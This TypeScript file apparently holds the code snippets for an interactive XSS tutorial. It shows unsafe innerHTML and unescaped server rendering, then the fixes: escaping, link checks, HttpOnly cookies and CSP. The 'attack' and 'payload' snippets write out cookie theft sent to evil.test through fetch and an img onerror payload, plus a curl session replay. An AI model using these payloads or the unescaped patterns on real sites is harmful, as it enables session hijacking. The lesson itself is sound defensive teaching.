// Code shown beside each demo. A trailing //#tag marks the lines a step lights up.
// Comments come from copy.ts so they follow the page language.
import type { XssCopy } from "./copy";

export const samples = (c: XssCopy["code"]) => {

const render = `const comment = form.comment.value;

// ${c.parsesHtml}
li.innerHTML = comment;                      //#html

// ${c.staysText}
li.textContent = comment;                    //#text

list.append(li);`;

const server = `app.post("/comments", async (req, res) => {   //#save
  await db.comments.insert({ body: req.body.text }); //#save
  res.redirect("/post/7");
});

app.get("/post/7", async (req, res) => {        //#load
  const comments = await db.comments.all();      //#load
  const items = comments.map((c) => \`<li>\${c.body}</li>\`); //#render
  res.send(\`<ul>\${items.join("")}</ul>\`);       //#render
});`;

const attack = `// ${c.victimBrowser}
const sid = document.cookie;                   //#runs
fetch("https://evil.test/c?" + sid);           //#send

// ${c.attackerLaptop}
curl -H "Cookie: \${sid}" https://blog.test/me  //#use`;

const unsafe = `// ${c.asTyped}
html = \`<p>\${text}</p>\`;                     //#text
html = \`<input value="\${text}">\`;            //#attr
html = \`<a href="\${text}">my site</a>\`;      //#link`;

const safe = `const escapeHtml = (s) => s
  .replaceAll("&", "&amp;").replaceAll("<", "&lt;") //#esc
  .replaceAll(">", "&gt;").replaceAll("\\"", "&quot;") //#esc
  .replaceAll("'", "&#39;");                     //#esc

html = \`<p>\${escapeHtml(text)}</p>\`;          //#text
html = \`<input value="\${escapeHtml(text)}">\`; //#attr

// ${c.jsLinks}
const ok = text.startsWith("https://") || text.startsWith("http://"); //#link
const url = ok ? text : "#";                   //#link
html = \`<a href="\${escapeHtml(url)}">my site</a>\`;  //#link`;

const headers = `res.cookie("sid", session.id, {            //#cookie
  secure: true,                               //#cookie
  httpOnly: true, // ${c.hidden} //#httponly
});

res.set("Content-Security-Policy",            //#csp
  "script-src 'self'");  // ${c.noInline}  //#csp`;

const payload = `<!-- ${c.storedComment} -->
<img src="x" onerror="                         //#run
  const sid = document.cookie;                 //#read
  fetch(\`https://evil.test/c?\${sid}\`);         //#send
">`;

  return { render, server, attack, unsafe, safe, headers, payload };
};
